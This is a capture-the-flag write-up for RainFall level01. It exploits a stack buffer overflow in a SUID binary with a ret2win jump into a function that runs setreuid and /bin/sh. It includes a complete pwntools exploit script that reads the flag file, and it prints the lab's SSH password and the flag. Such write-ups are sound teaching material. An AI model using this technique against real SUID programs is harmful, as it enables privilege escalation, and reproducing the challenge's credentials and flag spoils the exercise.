# RainFall level01 — `ono` (ret2win / Code Reuse)

- **Goal**: Exploit the SUID binary `/home/level01/ono` (SUID flag01, uid 1018) to get a shell and read `/home/flag01/.pass`.
- **Flag**: `3309s5bx9kagi0z0qt0erxvivievlh86`
- **Vulnerability**: `read(0, op_id, 256)` in `run_diagnostic` — 256 bytes into a 64-byte buffer (CWE-120).
- **Technique**: overwrite the return address with an address **just past the condition branch** (`0x401292`) inside the binary's own `maintenance_exec`, reusing its `setreuid`+`execl("/bin/sh")`.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Direct return-address overwrite |
| NX | Enabled | No shellcode → reuse existing code (ret2win) |
| PIE | None (0x400000) | `.text` addresses fixed → hardcode `0x401292` |
| CET / IBT | Marked | IBT does not cover `ret` (backward edge) → entering at a non-`endbr64` address is allowed |
| ASLR | Disabled | Addresses fixed |

> ret2win means no libc leak / gadgets needed. One internal address, `0x401292`, is enough.

---

## 2. Vulnerability & Offset

```c
char op_id[64];
read(STDIN_FILENO, op_id, 256);   // up to 256 bytes into a 64-byte buffer
```

```
[rbp-0x40] op_id[64]        = 64
[rbp]      Saved RBP        =  8   (72 so far)
[rbp+0x08] Return Address   =  8   <- target
```

**→ Offset = 72.** (The later `strncpy`/`strncmp` do not hit `exit(1)` because `ctx.retries=3`, so we reach `leave;ret`.)

### Stack diagram — frame of `run_diagnostic` at `read()`

```
               ┌─────────────────────────────────┐  high addr
   rbp+0x08    │ return address            (8)    │ ◄── p64(0x401292)  → into maintenance_exec,
               ├─────────────────────────────────┤        past the `code==0xdeadbeef` check
   rbp+0x00    │ saved RBP                 (8)    │ ◄──┐ b"A"*72  (fills op_id + saved RBP)
               ├─────────────────────────────────┤    │
   rbp-0x40    │ op_id[64]                (64)    │ ◄──┘ read(…,256) writes up to 256B ▲
               └─────────────────────────────────┘  low addr

payload = b"A"*72 + p64(0x401292)
```

No canary and NX is irrelevant here (we reuse existing code), so the single
overwritten return address is the whole exploit — it jumps *inside* the `if` block
of `maintenance_exec`, which runs `setreuid` + `execl("/bin/sh")`.

---

## 3. Why `0x401292` and not `0x401276`

```c
static void maintenance_exec(long code){
    if (code == 0xdeadbeefL) {
        setreuid(geteuid(), geteuid());
        execl("/bin/sh", "sh", NULL);
    }
}
```

```
401276 endbr64 ... 401283 mov [rbp-0x18], rdi   ; store code
401287 mov eax, 0xdeadbeef
40128c cmp [rbp-0x18], rax
401290 jne 4012ca                 ; exit if mismatch
401292 call geteuid@plt           ; [first insn of the if block] <- jump here
4012a2 call setreuid@plt
4012c5 call execl@plt
```

- **Jumping to the function start (`0x401276`)** makes `RDI` (leftover from the preceding `puts`) be treated as `code` → caught by `cmp/jne` → exits.
- **Jumping directly to `0x401292`** skips the prologue and the `cmp/jne` check, running from inside the `if` block.

---

## 4. Exploit

```python
payload = b"A"*72 + p64(0x401292)
```

> ⚠️ **Why a plain pipe (`payload | ono`) fails**: `run_diagnostic` calls `read(0, op_id, 256)` **once**, swallowing both the payload and any shell commands → the spawned `/bin/sh` only gets EOF and dies. You must **send the payload first so `read` consumes it, then feed commands once the shell is up.**

Delivery is **pwntools + SSH, single-shot**. Because `read(0, op_id, 256)` fires once,
we `send` the payload, pause for `/bin/sh` to come up, then `sendline` the command.

```python
import time
from pwn import *
context.clear(arch='amd64', os='linux')

MAINTENANCE, PAD = 0x401292, 72      # No PIE -> fixed address, offset 72

shell = ssh(host='localhost', user='level01', port=4242,
            password='czugaihitjx0lys47blkh0qwtzz1c9g6')
io = shell.process(['/home/level01/ono'], env={})

io.send(b'A'*PAD + p64(MAINTENANCE))     # overwrite return address -> maintenance_exec
time.sleep(0.3)                          # let read() return and /bin/sh spawn first
io.sendline(b'cat /home/flag01/.pass; exit')
print(io.recvall(timeout=5).decode(errors='replace'))
```

**Result:**
```
uid=1018(flag01) gid=1007(level01) ...
3309s5bx9kagi0z0qt0erxvivievlh86
```

---

## 5. Likely Q&A

- **Why `0x401292`?** → The function start hits the `code==0xdeadbeef` check; jumping past it skips the condition entirely.
- **Canary?** → None → overwrite the return address directly at offset 72.
- **Why feed commands separately?** → A single `read(256)` eating payload+commands makes the shell die on EOF.
- **IBT is on — why not blocked?** → IBT does not apply to `ret` (backward edge).

## References
- ret2win: https://ir0nstone.gitbook.io/notes/types/stack/return-to-win
- CWE-120: https://cwe.mitre.org/data/definitions/120.html
